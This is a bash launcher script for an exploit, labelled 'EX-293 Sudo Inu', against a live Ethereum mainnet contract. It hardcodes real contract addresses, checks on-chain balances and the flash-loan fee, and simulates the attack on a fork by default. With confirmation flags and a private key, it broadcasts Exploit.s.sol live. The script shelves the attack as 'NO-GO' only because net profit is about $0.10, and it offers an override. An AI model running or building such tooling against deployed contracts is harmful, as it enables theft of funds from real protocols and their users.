#!/usr/bin/env bash
# EX-293 Sudo Inu exploit launcher (Ethereum mainnet chain id 1) — NO-GO package.
# Default = DRY-RUN simulation on RPC_URL/block (no key needed; uses SIMULATOR via vm.prank).
# Live broadcast requires --broadcast AND CONFIRM_BROADCAST=YES AND CONFIRM_NO_GO_OVERRIDE=YES
# AND PRIVATE_KEY env (never stored here).
set -euo pipefail
cd "$(dirname "$0")"
: "${RPC_URL:=https://ethereum-rpc.publicnode.com}"
export RPC_URL
MODE="dry-run"; BLOCK=""
if [[ "${1:-}" == "--broadcast" ]]; then MODE="broadcast"; shift || true
elif [[ "${1:-}" == "--dry-run" ]]; then shift || true; fi
if [[ $# -gt 0 && "${1:-}" =~ ^[0-9]+$ ]]; then BLOCK="$1"; fi
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$CHAIN_ID" == "1" ]] || { echo "ABORT: RPC_URL chain id is $CHAIN_ID, expected 1" >&2; exit 2; }
MC=0x32E9BB1E0E03fdaC8131De202Be2f55AceDB349f
SNACK=0x93b743Fb12a2677adB13093f8eA8464A436DA008
VAULT=0xBA12222222228d8Ba445958a75a0704d566BF2C8
WETH=0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2
MCBAL="$(cast call "$SNACK" 'balanceOf(address)(uint256)' "$MC" --rpc-url "$RPC_URL" | awk '{print $1}')"
VBAL="$(cast call "$WETH" 'balanceOf(address)(uint256)' "$VAULT" --rpc-url "$RPC_URL" | awk '{print $1}')"
FC="$(cast call "$VAULT" 'getProtocolFeesCollector()(address)' --rpc-url "$RPC_URL" | awk '{print $1}')"
FEE="$(cast call "$FC" 'getFlashLoanFeePercentage()(uint256)' --rpc-url "$RPC_URL" | awk '{print $1}')"
python3 -c "import sys; sys.exit(0 if int('$MCBAL')>0 and int('$VBAL')>=1700000000000000000 and int('$FEE')==0 else 1)" || { echo "ABORT: state changed (MC SNACK=$MCBAL Vault WETH=$VBAL flashFee=$FEE)" >&2; exit 2; }
echo "Preflight OK: chain=1 MC_SNACK=$MCBAL Vault_WETH=$VBAL flashFee=$FEE"
if [[ "$MODE" == "broadcast" ]]; then
  [[ "${CONFIRM_BROADCAST:-}" == "YES" ]] || { echo "ABORT: live broadcast requires CONFIRM_BROADCAST=YES" >&2; exit 2; }
  [[ "${CONFIRM_NO_GO_OVERRIDE:-}" == "YES" ]] || { echo "ABORT: EX-293 is NO-GO (net ~\$0.10 << \$5); set CONFIRM_NO_GO_OVERRIDE=YES to override" >&2; exit 2; }
  [[ -n "${PRIVATE_KEY:-}" ]] || { echo "ABORT: PRIVATE_KEY env required" >&2; exit 2; }
  echo "LIVE BROADCAST MODE (NO-GO override): key read from env only."
  forge script script/Exploit.s.sol:Exploit --rpc-url "$RPC_URL" --broadcast --slow -vv
else
  echo "DRY-RUN MODE: simulating on RPC_URL fork; no transaction will be broadcast."
  ARGS=(--rpc-url "$RPC_URL")
  if [[ -n "$BLOCK" ]]; then ARGS+=(--fork-block-number "$BLOCK"); fi
  forge script script/Exploit.s.sol:Exploit "${ARGS[@]}" -vv
fi
